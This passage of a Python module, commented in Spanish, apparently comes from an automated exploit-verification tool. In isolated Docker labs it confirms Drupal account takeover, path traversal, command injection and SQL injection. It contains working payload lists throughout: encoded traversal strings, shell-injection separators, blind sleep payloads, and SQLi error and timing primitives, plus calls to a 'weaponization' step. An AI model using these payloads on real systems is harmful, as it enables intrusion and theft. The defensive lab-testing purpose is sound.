            # de usos de sub_sess, que si pueden necesitarlo para alcanzar el endpoint).
            resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                               data=payload if m != "GET" else None,
                               params=payload if m == "GET" else None, timeout=20,
                               headers={"Authorization": None})
            res.evidence["status_code_respuesta"] = resp.status_code
            step("capturando pantalla: petición atacante enviada al endpoint...")
            _atk_png = _screenshot_response(boot.base_url + endpoint, m, resp.status_code, (resp.text or "")[:2000])
            if _atk_png:
                boot.shots.append({"png_b64": _atk_png,
                                   "caption_es": f"Petición atacante ({m} {endpoint}) — intento de account takeover",
                                   "caption_en": f"Attack request ({m} {endpoint}) — account takeover attempt",
                                   "url": boot.base_url + endpoint})
        except Exception as e:
            res.detail = f"la peticion fallo: {e}"
            return res

        confirmed = False
        if new_pass:
            step("confirmando: intentando iniciar sesion de nuevo como el admin con la password "
                 "NUEVA (la que esta peticion fijo)...")
            confirm_sess = _drupal_login(boot.base_url, boot.admin_user, new_pass)
            confirmed = confirm_sess is not None
            res.evidence["segundo_login_password_nueva"] = confirmed
        elif new_email:
            step("confirmando: releyendo el registro del usuario (uid=1) via Drush para "
                 "comprobar el email cambiado...")
            r = lab.drush("user:information", boot.admin_user, "--format=json", timeout=30)
            actual_email = ""
            try:
                import json as _json
                info = _json.loads(r.stdout or "{}")
                first = next(iter(info.values())) if isinstance(info, dict) and info else {}
                actual_email = (first.get("mail") or "").strip()
            except Exception:
                pass
            confirmed = actual_email == new_email
            res.evidence["email_tras_peticion"] = actual_email
            res.evidence["email_esperado"] = new_email

        if confirmed:
            res.verified = True
            res.ok = True
            res.detail = (f"ACCOUNT TAKEOVER confirmado: la sesion de bajo privilegio "
                          f"('{boot.sub_user}') cambio de verdad la cuenta del superusuario "
                          f"(uid={admin_uid}) -- confirmado por un SEGUNDO login/lectura "
                          f"independiente, no por el codigo de la respuesta")
            step("VERIFICADO: account takeover confirmado en Drupal.")
            step("capturando pantalla: account takeover verificado...")
            _win_png = _screenshot_response(boot.base_url + endpoint, m, 200, "account takeover confirmado en Drupal")
            if _win_png:
                boot.shots.append({"png_b64": _win_png,
                                   "caption_es": "VERIFICADO — account takeover confirmado en laboratorio Drupal",
                                   "caption_en": "VERIFIED — account takeover confirmed in Drupal lab",
                                   "url": boot.base_url + endpoint})
        else:
            res.ok = True
            res.detail = ("se envio la peticion pero el efecto no se confirmo -- el account "
                          "takeover no se confirmo (puede que el endpoint/parametro no sean los "
                          "reales, o que el controlador si compruebe el uid contra la sesion)")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_path_traversal(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, path_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Segunda clase de Drupal ("poco a poco"): equivalente a verify_wordpress_path_traversal
    (mismo patron de fichero canario con secreto aleatorio). Planta un secreto en una ruta REAL
    del sistema de ficheros del contenedor (fuera de web/, via write_canary -- docker exec
    directo, no toca el modulo ni la base de datos), y confirma que el endpoint lo filtra literal
    al pedirlo con varias profundidades/codificaciones de '../' -- no una deduccion por status
    code. Mismo catalogo de variantes que la version de WordPress (URL-encoded, doble-encoded,
    backslash, bypass '....//' , null-byte), porque el sistema de ficheros subyacente (Linux) es
    el mismo; lo unico que cambia es que el usuario que ataca es un usuario Drupal autenticado de
    bajo privilegio en vez de un subscriber de WordPress."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    path_param = path_param_hint or _pick_param(parameters, _PATH_HINTS)
    if not path_param:
        res.detail = "no se identifico el parametro que lleva la ruta/fichero objetivo"
        res.limitations.append("la verificacion de path-traversal necesita saber que parametro "
                               "lleva la ruta/nombre de fichero; afina 'parameters' en la "
                               "hipotesis del LLM o pasalo a mano (path_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_canary_{_token()}.txt"
        step(f"plantando fichero canario con un secreto aleatorio en {canary_path} (dentro del "
             f"propio contenedor, fuera del docroot)...")
        if not lab.write_canary(canary_path, secret):
            res.detail = f"no se pudo plantar el fichero canario en {canary_path}"
            return res
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "path_param": path_param, "canary_path": canary_path, "canary_secret": secret,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        rel = canary_path.lstrip("/")
        depths = (2, 4, 6, 8, 10, 12)
        attempts = [rel, canary_path]
        attempts += [("../" * n) + rel for n in depths]
        attempts += [("..%2f" * n) + rel for n in depths]
        attempts += [("%2e%2e%2f" * n) + rel for n in depths]
        attempts += [("%252e%252e%252f" * n) + rel for n in depths]
        attempts += [("..\\" * n) + rel for n in depths]
        attempts += [("....//" * n) + rel for n in depths]
        attempts += [rel + "%00", canary_path + "%00"]

        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[path_param] = payload_value
            step(f"probando {m} {endpoint} con {path_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                # recorte del primer intento -- evidencia que lee el bucle de aprendizaje-y-
                # reintento del LLM cuando nada se confirma (ver verify_generic_path_traversal,
                # mismo fix aplicado aqui).
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — path traversal", highlight="")
            tried.append({"payload": payload_value, "status": resp.status_code,
                          "secret_presente": secret in (resp.text or "")})
            if secret in (resp.text or ""):
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: el secreto plantado aparecio literal en la respuesta con "
                     f"{path_param}={payload_value!r}.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "VERIFICADO — secreto filtrado con {path_param}={payload_value!r}", highlight=secret)
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"PATH TRAVERSAL confirmado: la peticion con {path_param}="
                          f"{res.evidence['payload_ganador']!r} devolvio el secreto exacto "
                          f"plantado en {canary_path} (fuera del docroot)")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de ruta/codificacion para "
                          f"{path_param} y ninguna devolvio el secreto plantado -- el traversal "
                          f"no se confirmo (puede necesitar otra profundidad de '../', otra "
                          f"codificacion, o el endpoint/parametro no son los reales)")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_exposure(
    module_source_dir: Optional[str], slug: Optional[str], endpoint: str,
    http_method: str, confirm_string: str = "", on_step=None, budget_s: float = 1200.0,
    parameters=None,
) -> "WpVerifyResult":
    """Verifica que un endpoint de Drupal (p.ej. /core/install.php) está accesible
    y devuelve la cadena esperada. Usado para CVEs tipo 'instalador expuesto' donde
    el RCE se obtiene al poder re-instalar Drupal, o para XSS reflejado en el instalador
    (parameters + confirm_string para verificar reflejo del payload).
    Funciona con módulos (module_source_dir + slug) o con sólo Drupal core
    (module_source_dir=None, slug=None)."""
    step = on_step or (lambda _m: None)
    res = WpVerifyResult()

    if not _docker_daemon_ok():
        res.available = False
        res.detail = "sin daemon Docker alcanzable"
        return res
    if not confirm_string:
        res.detail = "verify_drupal_exposure necesita confirm_string para confirmar el acceso"
        return res

    # If a module source is given, validate it exists before booting
    _has_module = bool(module_source_dir and slug and
                       os.path.isdir(os.path.join(module_source_dir, slug)))

    lab = _Lab(_token())
    try:
        root_pw, db_pw = secrets.token_urlsafe(16), secrets.token_urlsafe(16)
        admin_user, admin_pass = "binoracle_admin", secrets.token_urlsafe(12)

        if not lab.ensure_drush_image(step):
            res.detail = "no se pudo construir/encontrar la imagen de Drupal+Drush"
            return res

        step("levantando laboratorio Drupal+MySQL aislado en Docker (red propia)...")
        lab.setup_network()
        if not lab.start_mysql(root_pw, db_pw):
            res.detail = f"MySQL no se pudo arrancar: {lab._last_run_error}"
            return res
        if not lab.mysql_ready(db_pw):
            res.detail = "MySQL no respondio a tiempo"
            return res

        step("MySQL listo; arrancando Drupal...")
        port = lab.start_drupal()
        if not port or not lab.http_ready(port):
            res.detail = "Drupal no respondio a tiempo"
            return res

        base_url = f"http://{_lab_host()}:{port}"
        step(f"Drupal listo en {base_url}; instalando via Drush...")
        r = lab.drush("site:install", "standard",
                      f"--db-url=mysql://drupal:{db_pw}@{lab.mysql}/drupal",
                      f"--account-name={admin_user}", f"--account-pass={admin_pass}",
                      "--site-name=binoracle-lab", "-y", timeout=180)
        if r.returncode != 0:
            res.detail = f"drush site:install fallo: {(r.stderr or r.stdout or '')[:300]}"
            return res

        if _has_module:
            step(f"copiando el modulo ({slug}) y activandolo...")
            if not lab.install_module(module_source_dir, slug):
                res.detail = "no se pudo copiar el modulo al laboratorio"
                return res
            r = lab.drush("pm:enable", slug, "-y", timeout=60)
            if r.returncode != 0:
                res.detail = f"activacion del modulo fallo: {(r.stderr or r.stdout or '')[:300]}"
                return res

        m = (http_method or "GET").upper()
        ep = endpoint or "/core/install.php"
        url = base_url.rstrip("/") + ep
        _params_dict = parameters if isinstance(parameters, dict) else (
            dict.fromkeys(parameters or [], "") if parameters else {})
        step(f"probando acceso a {ep} en Drupal instalado (confirm_string={confirm_string!r})...")
        try:
            # _http_request (no requests.request directo): punto unico de entrada HTTP
            # compartido por TODOS los verificadores -- reintenta automaticamente si el
            # laboratorio Drupal+MySQL recien levantado aun no esta listo del todo (error
            # TCP transitorio a mitad de verificacion) y, si hay un Burp MCP configurado
            # (ver configure_burp_mcp), enruta esta peticion por ahi igual que el resto en
            # vez de saltarselo con una llamada directa a requests.
            resp = _http_request(
                m, url, allow_redirects=True, timeout=20, verify=False,
                data=_params_dict if m != "GET" and _params_dict else None,
                params=_params_dict if m == "GET" and _params_dict else None)
            body = resp.text or ""
            step(f"respuesta: HTTP {resp.status_code}, {len(body)}B")
            # Check confirm_string; for XSS also verify it's not HTML-escaped
            _cs_lower = (confirm_string or "").lower()
            # Eco de peticion: si la pagina solo refleja la URL/params enviados, el
            # confirm_string no es evidencia de explotacion (mismo guard que genericverify).
            from .genericverify import _strip_payload_echo as _sp_echo_drupal
            _cmp = _sp_echo_drupal(body, confirm_string, url, _params_dict) if confirm_string else body
            _cs_in_body = _cs_lower in _cmp.lower()
            # For XSS: reject if the string appears only HTML-escaped (&lt;...&gt;)
            _body_escaped = _cmp.replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&").replace("&#039;", "'").replace("&quot;", '"')
            _cs_unescaped = _cs_lower in _body_escaped.lower() and "&lt;" + _cs_lower[:3] not in _cmp.lower()
            _static_hit = None
            if (_cs_in_body or _cs_unescaped) and _params_dict:
                # Negative control: with attacker-supplied params, the confirm string must
                # not already be present on the bare endpoint (generic page text).
                from .genericverify import _confirm_string_in_baseline
                _static_hit = _confirm_string_in_baseline(
                    confirm_string, base_url, ep, method=m, target_url=url)
            if _static_hit:
                res.ok = True
                res.evidence["not_verified_reason"] = (
                    "confirm_string tambien aparece en la respuesta sin payload (baseline) -- "
                    "contenido generico de la pagina, no prueba de explotacion")
                res.detail = "LEAD (no confirmado): confirm_string presente tambien en baseline"
                res.evidence["body_excerpt"] = body[:300]
            elif _cs_in_body or _cs_unescaped:
                res.verified = True
                res.ok = True
                res.confidence = "confirmed"
                res.detail = (f"confirm_string {confirm_string!r} encontrado en {ep} "
                              f"(HTTP {resp.status_code}) — el instalador está accesible "
                              f"en un Drupal ya instalado")
                res.evidence.update({
                    "endpoint": ep,
                    "http_status": resp.status_code,
                    "confirm_string": confirm_string,
                    "body_excerpt": body[:500],
                })
            else:
                res.detail = (f"confirm_string {confirm_string!r} no encontrado en {ep} "
                              f"(HTTP {resp.status_code})")
                res.evidence["body_excerpt"] = body[:300]
        except Exception as e:
            # Exception generica (no solo requests.exceptions.RequestException): _http_request
            # puede enrutar por Burp MCP (BurpMCPError) en vez de requests directo -- ver arriba.
            res.detail = f"error HTTP al acceder a {ep}: {e}"
    finally:
        lab.teardown()
    return res


def verify_drupal_command_injection(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, cmd_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Tercera clase de Drupal ("poco a poco"): equivalente a verify_wordpress_command_injection.
    Misma prueba dura (el payload pide `$(( a + b ))` para dos numeros aleatorios; si la SUMA, que
    nunca aparece en el payload enviado, sale en la respuesta, es prueba de ejecucion real de un
    shell remoto) y el mismo fallback ciego por temporizacion (sleep) cuando la salida nunca se
    refleja -- la logica de deteccion no depende del CMS, solo el laboratorio que la rodea."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    cmd_param = cmd_param_hint or _pick_param(parameters, _CMD_HINTS)
    if not cmd_param:
        res.detail = "no se identifico el parametro que llega al comando del sistema"
        res.limitations.append("la verificacion de command injection necesita saber que "
                               "parametro llega al comando; afina 'parameters' en la hipotesis "
                               "del LLM o pasalo a mano (cmd_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        a, b = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
        expected = a + b
        calc = f"$(( {a} + {b} ))"
        attempts = [
            f"; echo {calc}", f"| echo {calc}", f"&& echo {calc}", f"|| echo {calc}",
            f"\necho {calc}\n", f"\r\necho {calc}\r\n",
            f"`echo {calc}`", f"$(echo {calc})",
            f"' ; echo {calc} ; '", f'" ; echo {calc} ; "',
            f"' && echo {calc} && echo '", f'" && echo {calc} && echo "',
            f"' | echo {calc} #", f'" | echo {calc} #',
            f";echo${{IFS}}{calc}", f";echo%09{calc}",
            f"; powershell -c \"{calc}\"", f"| powershell -c \"{calc}\"",
            f"echo {calc}", calc,
        ]
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "cmd_param": cmd_param, "a": a, "b": b, "suma_esperada": expected,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[cmd_param] = payload_value
            step(f"probando {m} {endpoint} con {cmd_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — command injection", highlight="")
            matched = bool(pattern.search(resp.text or ""))
            tried.append({"payload": payload_value, "status": resp.status_code, "suma_presente": matched})
            if matched:
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: la respuesta contiene {expected} (={a}+{b}), calculado por un "
                     f"shell remoto -- ese numero no aparece en el payload enviado.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                          f"VERIFICADO — RCE: suma {expected} en respuesta", highlight=str(expected))
                break
        res.evidence["intentos"] = tried

        sleep_evidence = None
        if not found:
            step("ninguna variante reflejo la suma; probando blind command injection por "
                 "temporizacion (sleep)...")
            base_payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            base_payload[cmd_param] = "1"
            try:
                t_base0 = time.time()
                boot.sub_sess.request(m, boot.base_url + endpoint,
                                      data=base_payload if m != "GET" else None,
                                      params=base_payload if m == "GET" else None, timeout=20)
                baseline_s = time.time() - t_base0
            except Exception:
                baseline_s = None
            sleep_n = 6
            sleep_attempts = [f"; sleep {sleep_n}", f"| sleep {sleep_n}", f"`sleep {sleep_n}`",
                              f"$(sleep {sleep_n})", f"&& sleep {sleep_n}"]
            # Fix: antes esto disparaba found=True con UNA sola medicion de tiempo (una
            # peticion base + una peticion con sleep), pero el detail generado decia
            # literalmente "retraso de forma CONSISTENTE" sin haber medido consistencia
            # alguna -- un solo dato de timing es ruido de red/servidor, no prueba. La
            # tecnica hermana de timing-blind para SQLi en este mismo fichero (mas abajo,
            # "time-based-blind") SI exige 2 repeticiones independientes del mismo payload
            # por encima del umbral antes de contar como encontrado. Replicado aqui para
            # que ambas tecnicas de timing sigan el mismo estandar de rigor.
            # Cada payload cuesta hasta 2 peticiones de ~sleep_n+15s (2 repeticiones
            # independientes); sin deadline, 5 payloads pueden acercarse a ~210s de
            # tiempo real -- se respeta budget_s igual que la tecnica hermana de
            # timing-blind para SQLi en este mismo fichero (mas abajo).
            _cmdi_tb_deadline = t0 + budget_s
            for sp in sleep_attempts:
                if time.time() >= _cmdi_tb_deadline:
                    step("command injection blind/timing: presupuesto de tiempo agotado antes "
                         "de probar todos los payloads de sleep -- se omiten los restantes.")
                    break
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                payload[cmd_param] = sp
                step(f"probando {m} {endpoint} con {cmd_param}={sp!r} (temporizacion, repeticion 1/2)...")
                try:
                    t0_s1 = time.time()
                    boot.sub_sess.request(m, boot.base_url + endpoint,
                                          data=payload if m != "GET" else None,
                                          params=payload if m == "GET" else None,
                                          timeout=sleep_n + 15)
                    elapsed_1 = time.time() - t0_s1
                except Exception:
                    continue
                delayed_1 = (baseline_s is not None and elapsed_1 - baseline_s >= sleep_n - 1.5)
                if not delayed_1:
                    sleep_evidence = {"payload": sp, "baseline_s": round(baseline_s, 2) if baseline_s else None,
                                      "elapsed_1_s": round(elapsed_1, 2), "retraso_consistente_2_repeticiones": False}
                    continue
                step(f"probando {m} {endpoint} con {cmd_param}={sp!r} (temporizacion, repeticion 2/2 "
                     f"para descartar ruido)...")
                try:
                    t0_s2 = time.time()
                    boot.sub_sess.request(m, boot.base_url + endpoint,
                                          data=payload if m != "GET" else None,
                                          params=payload if m == "GET" else None,
                                          timeout=sleep_n + 15)
                    elapsed_2 = time.time() - t0_s2
                except Exception:
                    continue
                delayed_2 = (baseline_s is not None and elapsed_2 - baseline_s >= sleep_n - 1.5)
                sleep_evidence = {"payload": sp, "baseline_s": round(baseline_s, 2) if baseline_s else None,
                                  "elapsed_1_s": round(elapsed_1, 2), "elapsed_2_s": round(elapsed_2, 2),
                                  "retraso_consistente_2_repeticiones": delayed_2}
                if delayed_2:
                    found = True
                    res.evidence["payload_ganador"] = sp
                    res.evidence["tecnica"] = "blind-timing"
                    step(f"VERIFICADO (blind/timing): la peticion con {sp!r} tardo "
                         f"{elapsed_1:.1f}s y {elapsed_2:.1f}s en 2 repeticiones independientes "
                         f"frente a {baseline_s:.1f}s de control.")
                    break
            res.evidence["blind_timing_intento"] = sleep_evidence

        if found:
            res.verified = True
            res.ok = True
            if res.evidence.get("tecnica") == "blind-timing":
                res.detail = (f"COMMAND INJECTION confirmada (blind/timing): la peticion con "
                              f"{cmd_param}={res.evidence['payload_ganador']!r} retraso la "
                              f"respuesta de forma consistente con 'sleep {sleep_n}' ejecutandose "
                              f"de verdad en un shell remoto")
            else:
                res.detail = (f"COMMAND INJECTION confirmada: la peticion con {cmd_param}="
                              f"{res.evidence['payload_ganador']!r} hizo que el servidor "
                              f"EJECUTARA {a}+{b} y devolviera {expected} en la respuesta")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de inyeccion (aritmetica "
                          f"reflejada) y de timing ciega para {cmd_param}, y ninguna confirmo la "
                          f"suma esperada ({a}+{b}={expected}) ni un retraso consistente -- la "
                          f"inyeccion de comandos no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def _sqli_dialect(db_backend: str) -> dict:
    """Backend-aware SQLi dialect primitives for verify_drupal_sqli (generic helper, not tied to
    one CVE -- reusable from any future caller/engine that needs the same MySQL-vs-PostgreSQL
    split). MySQL and PostgreSQL diverge on: comment syntax (Postgres has no '#' line comment),
    error-based extraction primitives (extractvalue/updatexml don't exist in Postgres; the
    cross-engine equivalent is a CAST error -- Postgres's error message echoes back the exact
    string it failed to cast, the same value-leak primitive as MySQL's extractvalue/updatexml
    XPath trick), the time-based sleep function name (SLEEP vs pg_sleep), and the version string
    shape (MySQL "X.Y.Z" vs PostgreSQL "PostgreSQL X.Y ..."). Found auditing CVE-2026-9082
    (Drupal core SA-CORE-2026-004): the vulnerable EntityQuery condition handler is reachable
    only when the site runs PostgreSQL -- against the default MySQL lab that code path is never
    hit, so no MySQL-shaped payload could ever confirm it no matter how real the injection is.
    Before this helper existed, db_backend="postgres" only changed which DB engine
    _bootstrap_drupal_lab started; the 4 SQLi techniques still only ever sent MySQL syntax."""
    is_pg = (db_backend or "mysql").lower() in ("postgres", "postgresql", "pgsql")
    return {
        "is_pg": is_pg,
        "version_re": r"PostgreSQL\s+[\d.]+" if is_pg else r"\b\d\.\d{1,2}\.\d{1,3}\b",
        "error_fns": (("cast((select version()) as int)",) if is_pg else
                      ("extractvalue(1,concat(0x7e,version()))",
                       "updatexml(1,concat(0x7e,version()),1)")),
        "sleep_fn": "pg_sleep" if is_pg else "SLEEP",
        "comments": ["-- -"] if is_pg else ["-- -", "#"],
    }


def verify_drupal_sqli(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, sqli_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
    json_key_envelope: str = "", extra_setup_script: str = "",
    db_backend: str = "mysql",
) -> WpVerifyResult:
    """Cuarta clase de Drupal ("poco a poco"): equivalente a verify_wordpress_sqli. Mismas TRES
    tecnicas, de mas a menos dura (ver la version de WordPress para el razonamiento completo):
    1) error-based (extractvalue/updatexml en MySQL, CAST en PostgreSQL) en varios contextos de
    comillas/comentario. 2) UNION-based (fuerza bruta de columnas) si error-based no filtro nada.
    3) boolean-blind diferencial, y 4) time-based blind (SLEEP/pg_sleep) como ultimo recurso.
    `db_backend` ("mysql" por defecto, o "postgres"/"postgresql"/"pgsql") selecciona TANTO el
    motor que `_bootstrap_drupal_lab` levanta como el dialecto SQL de las 4 tecnicas de arriba --
    algunos CVEs reales de Drupal solo son alcanzables cuando el sitio corre PostgreSQL (p.ej.
    CVE-2026-9082 / SA-CORE-2026-004: el EntityQuery condition handler vulnerable vive en el
    backend PostgreSQL de Drupal core; contra el lab MySQL por defecto ese codigo nunca se
    ejecuta, asi que ningun payload -- ni siquiera uno 100% correcto -- podria confirmar nada).
    Antes de este fix, `db_backend="postgres"` solo cambiaba el motor de BD del laboratorio; las
    4 tecnicas seguian mandando SOLO sintaxis MySQL (extractvalue/updatexml/SLEEP, que no existen
    en Postgres), asi que el lab arrancaba bien pero la verificacion nunca podia confirmar nada
    contra un backend Postgres real. Generalizado (no especifico de un CVE): ambos backends usan
    exactamente el mismo flujo de 4 tecnicas, solo con las primitivas (`_error_fns`, `_sleep_fn`,
    `_version_re`, comentarios) resueltas por `_is_pg` al principio de la funcion.

    `json_key_envelope` (opcional): forma REAL encontrada auditando CVE-2026-15081 /
    SA-CONTRIB-2026-072 (modulo contrib Location Selector, filtro de Views
    LocationSelectorFilter::opEqual(), <1.3.0). Alli el parametro HTTP expuesto no es el valor
    SQL en si -- Drupal Views exige que `$this->value` sea JSON valido (`json_decode()`), y el
    codigo vulnerable extrae `key($values['selected'])` (la CLAVE de un objeto anidado, no un
    valor) y la concatena cruda dentro de `JSON_CONTAINS_PATH(campo, 'one', '$."selected"."` .
    $value . `"')`. Las CUATRO tecnicas de arriba asumen lo contrario (que el valor crudo del
    parametro ES directamente el fragmento SQL, splice-able con un sufijo de contexto como en
    _bootstrap_drupal_sqli/_SQLI_CONTEXTS de genericverify.py) -- ninguna combinacion de esas
    produce JSON valido, asi que contra esta forma real NUNCA llegan ni a ejecutar la consulta
    (json_decode() falla primero y opEqual() ni se acerca al query builder). Cuando se pasa este
    parametro (una plantilla con el placeholder literal "{key}" una vez, p.ej.
    '{"selected":{"{key}":"1"}}'), cada candidato que las 4 tecnicas ya construyen (ctx/fn/
    comentario, o el par true/false, o el par slow/fast) se sustituye en "{key}" ANTES de
    enviarse, para que el parametro siga siendo JSON valido con el payload viviendo en la clave
    anidada -- sin duplicar las 4 tecnicas ya escritas. Las comillas dobles literales dentro del
    payload (los pares boolean-blind con contexto `"`) se escapan a mano para no romper el JSON
    por accidente; no cambia que payload GANA, solo evita falsos "no JSON" en esos 2/5 pares.
    Auditado en vivo contra el modulo REAL descargado de git.drupalcode.org (tag 8.x-1.2, la
    ultima anterior al fix 8.x-1.3): time-based blind confirmado (~5.1s vs ~0.2s de base, 2
    repeticiones independientes) con el payload clave `x' OR SLEEP(5) OR '` -- rompe la cadena de
    un solo nivel, inyecta la condicion, y REABRE una cadena de un caracter que absorbe el `"`
    fijo que el propio codigo vulnerable siempre antepone a su `'` de cierre (ese `"` suelto,
    fuera de cualquier cadena, es justo lo que revento los primeros intentos con comentario `-- `:
    comentar hasta fin de linea tambien se come el parentesis de cierre de la subconsulta que
    Views agrega DESPUES, en la misma linea -- nunca se llega a enviar ese modulo real a este
    repo, solo se uso para auditar la forma; el test commiteado reproduce la forma con un modulo
    sintetico, igual que hizo joomlaverify.py con CVE-2025-40636).

    `extra_setup_script` (opcional, tambien de esa misma auditoria): a diferencia de las demas
    clases de Drupal ya soportadas (account-takeover/path-traversal/...), que son atacables
    apenas `pm:enable` activa el modulo, la precondicion que la propia advisory describe para
    este CVE ("una View que use el filtro afectado Y este configurada para aceptar entrada de
    usuario") exige configurar algo MAS ALLA de activar el modulo: un campo del tipo que expone
    el filtro, un nodo real con ese campo poblado (si no, el JOIN no tiene fila sobre la que
    evaluar la expresion WHERE y SLEEP() nunca se ejecuta), y una View con ese filtro expuesto.
    `_bootstrap_drupal_lab` no sabe nada de esto (ninguna CVE anterior lo necesito). Si se pasa
    una cadena con codigo PHP, se copia al contenedor y se ejecuta con `drush scr` justo despues
    de que el modulo este activo y ANTES de atacar -- auditado en vivo contra el modulo real:
    `\\Drupal\\field\\Entity\\FieldStorageConfig`/`FieldConfig::create()` para el campo,
    `Node::create()` para el nodo, y `\\Drupal\\views\\Entity\\View::create()` con un array que
    reproduce exactamente el esquema de una View real (filtro `plugin_id` = lo que el propio
    `hook_field_views_data_alter()` del modulo registra automaticamente para su tipo de campo),
    seguido de `drupal_flush_all_caches()`. No es un mecanismo generico de instalacion -- es
    exactamente el script, verbatim, que de verdad dejo el sitio en el estado que esta CVE
    necesita; si una segunda CVE real necesitara algo parecido, generalizar entonces."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    params_list = list(parameters.keys()) if isinstance(parameters, dict) else list(parameters or [])
    sqli_param = sqli_param_hint or _pick_param(parameters, _SQLI_HINTS) or (params_list[0] if params_list else "")
    if not sqli_param:
        res.detail = "no se identifico el parametro a inyectar"
        res.limitations.append("la verificacion de SQLi necesita al menos un parametro; afina "
                               "'parameters' en la hipotesis del LLM o pasalo a mano "
                               "(sqli_param_hint)")
        return res

